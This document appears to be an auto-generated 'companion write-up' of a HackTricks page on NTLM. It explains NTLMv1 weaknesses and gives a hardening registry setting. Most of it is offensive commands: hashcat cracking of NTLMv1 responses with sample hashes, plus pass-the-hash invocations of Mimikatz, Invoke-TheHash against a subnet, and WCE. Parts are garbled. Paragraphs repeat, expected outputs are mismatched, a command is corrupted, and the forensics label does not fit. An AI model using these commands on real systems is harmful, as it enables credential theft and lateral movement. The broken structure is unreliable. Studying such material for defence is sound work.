# NTLM

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0687F68591CE679D`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/ntlm/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/ntlm/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `memory_forensics`
**Platform:** Unknown
**Difficulty:** 

## Description

The challenge length is 8 bytes and the response is 24 bytes long. The hash NT (16bytes) is divided in 3 parts of 7bytes each (7B + 7B + (2B+0x00\*5)): the last part is filled with zeros. Then, the challenge is ciphered separately with each part and the resulting ciphered bytes are joined. Total: 8B + 8B + 8B = 24Bytes. Problems: Lack of randomness The 3 parts can be attacked separately to find the NT hash DES is crackable The 3º key is composed always by 5 zeros. Given the same challenge the response will be same. So, you can give as a challenge to the victim the string "1122334455667788" and attack the response used precomputed rainbow tables.

## Concept

The challenge length is 8 bytes and the response is 24 bytes long. The hash NT (16bytes) is divided in 3 parts of 7bytes each (7B + 7B + (2B+0x00\*5)): the last part is filled with zeros. Then, the challenge is ciphered separately with each part and the resulting ciphered bytes are joined. Total: 8B + 8B + 8B = 24Bytes. Problems: Lack of randomness The 3 parts can be attacked separately to find the NT hash DES is crackable The 3º key is composed always by 5 zeros. Given the same challenge the response will be same. So, you can give as a challenge to the victim the string "1122334455667788" and attack the response used precomputed rainbow tables.

## Objective

Reproduce the documented solution for NTLM and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Registry
- NTLMv1 attack with hashcat
- NTLMv1 attack with hashcat (command 2)
- NTLMv1 attack with hashcat (command 3)

## Tools

python, file, hashcat, smbclient, impacket, responder, evil-winrm

## Phases

### analysis: Registry

This will set the level 5: Possible values:

Documented artifact:
0 - Send LM & NTLM responses
1 - Send LM & NTLM responses, use NTLMv2 session security if negotiated
2 - Send NTLM response only
3 - Send NTLMv2 response only
4 - Send NTLMv2 response only, refuse LM
5 - Send NTLMv2 response only, refuse LM & NTLM

**Expected:** reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa\ /v lmcompatibilitylevel /t REG_DWORD /d 5 /f

### exploitation: NTLMv1 attack with hashcat

NTLMv1 can also be broken with the NTLMv1 Multi Tool https://github.com/evilmog/ntlmv1-multi which formats NTLMv1 messages im a method that can be broken with hashcat. The command would output the below: Create a file with the contents of: Run hashcat (distributed is best through a tool such as hashtopolis) as this will take several days otherwise. In this case we know the password to this is password so we are going to cheat for demo purposes: We now need to use the hashcat-utilities to convert

```bash
python3 ntlmv1.py --ntlmv1 hashcat::DUSTIN-5AA37877:76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595:1122334455667788
```

**Expected:** ['hashcat', '', 'DUSTIN-5AA37877', '76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D', '727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595', '1122334455667788']

Hostname: DUSTIN-5AA37877
Username: hashcat
Challenge: 1122334455667788
LM Response: 76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D
NT Response: 727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
CT1: 727B4E35F947129E
CT2: A52B9CDEDAE86934
CT3: BB23EF89F50FC595

To Calculate final 4 characters of NTLM hash use:
./ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

To crack with hashcat create a file with the following contents:
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788

To crack with hashcat:
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1

To Crack with crack.sh use the following token
NTHASH:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595

### exploitation: NTLMv1 attack with hashcat (command 2)

NTLMv1 can also be broken with the NTLMv1 Multi Tool https://github.com/evilmog/ntlmv1-multi which formats NTLMv1 messages im a method that can be broken with hashcat. The command would output the below: Create a file with the contents of: Run hashcat (distributed is best through a tool such as hashtopolis) as this will take several days otherwise. In this case we know the password to this is password so we are going to cheat for demo purposes: We now need to use the hashcat-utilities to convert

```bash
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788
```

**Expected:** ['hashcat', '', 'DUSTIN-5AA37877', '76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D', '727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595', '1122334455667788']

Hostname: DUSTIN-5AA37877
Username: hashcat
Challenge: 1122334455667788
LM Response: 76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D
NT Response: 727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
CT1: 727B4E35F947129E
CT2: A52B9CDEDAE86934
CT3: BB23EF89F50FC595

To Calculate final 4 characters of NTLM hash use:
./ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

To crack with hashcat create a file with the following contents:
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788

To crack with hashcat:
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1

To Crack with crack.sh use the following token
NTHASH:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595

### exploitation: NTLMv1 attack with hashcat (command 3)

NTLMv1 can also be broken with the NTLMv1 Multi Tool https://github.com/evilmog/ntlmv1-multi which formats NTLMv1 messages im a method that can be broken with hashcat. The command would output the below: Create a file with the contents of: Run hashcat (distributed is best through a tool such as hashtopolis) as this will take several days otherwise. In this case we know the password to this is password so we are going to cheat for demo purposes: We now need to use the hashcat-utilities to convert

```bash
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1
```

**Expected:** ['hashcat', '', 'DUSTIN-5AA37877', '76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D', '727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595', '1122334455667788']

Hostname: DUSTIN-5AA37877
Username: hashcat
Challenge: 1122334455667788
LM Response: 76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D
NT Response: 727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
CT1: 727B4E35F947129E
CT2: A52B9CDEDAE86934
CT3: BB23EF89F50FC595

To Calculate final 4 characters of NTLM hash use:
./ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

To crack with hashcat create a file with the following contents:
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788

To crack with hashcat:
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1

To Crack with crack.sh use the following token
NTHASH:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595

### analysis: **Mimikatz**

Needs to be run as administrator This will launch a process that will belongs to the users that have launch mimikatz but internally in LSASS the saved credentials are the ones inside the mimikatz parameters. Then, you can access to network resources as if you where that user (similar to the runas /netonly trick but you don't need to know the plain-text password).

```bash
Invoke-Mimikatz -Command '"sekurlsa::pth /user:username /domain:domain.tld /ntlm:NTLMhash /run:powershell.exe"'
```

### analysis: Invoke-TheHash

This function is a mix of all the others. You can pass several hosts, exclude someones and select the option you want to use (_SMBExec, WMIExec, SMBClient, SMBEnum_). If you select any of SMBExec and WMIExec but you don't give any _Command_ parameter it will just check if you have enough permissions.

**Expected:** Invoke-TheHash -Type WMIExec -Target {target_ip}/24 -TargetExclude {target_ip} -Username Administ -ty    h F6F38B793DB6A94BA04A52F1D3EE92F0

### analysis: Windows Credentials Editor (WCE)

Needs to be run as administrator This tool will do the same thing as mimikatz (modify LSASS memory).

Documented artifact:
wce.exe -s :::

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/ntlm/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/ntlm/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
